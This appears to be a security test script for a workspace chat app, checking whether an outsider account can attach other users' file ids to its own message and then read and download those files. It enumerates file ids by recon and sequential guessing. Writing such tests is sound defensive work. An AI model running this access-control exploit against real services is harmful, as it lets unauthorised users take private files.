#!/usr/bin/env bash
# Attack: attach someone else's file to my own message.
#
# file_ids on a new message must be the caller's own uploads. If the app does
# not check the uploader, the outsider can attach any file id to a message in a
# workspace it owns. The response then carries the file's name, and an app that
# decides "may download" from "can see a message with this file" now lets the
# outsider download it. The outsider works only inside its own new workspace.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
slug="rt-$(date +%s | tail -c 7)$RANDOM"
own=$(api "$t" POST /api/workspaces "{\"slug\":\"$slug\",\"name\":\"x\"}" | harvest channel | head -1)
[ -z "$own" ] && exit 0
ids=$( { recon "$t"; for c in $(channel_ids "$t"); do api "$t" GET "/api/channels/$c/messages?limit=200"; done; } | harvest file; seq 1 "$N")
for f in $(printf '%s\n' "$ids" | awk '!s[$0]++'); do
  api "$t" POST "/api/channels/$own/messages" "{\"body\":\"x\",\"file_ids\":[$(jid "$f")]}"
  api "$t" GET "/api/files/$f"
  api "$t" GET "/api/files/$f/download"
done | flags
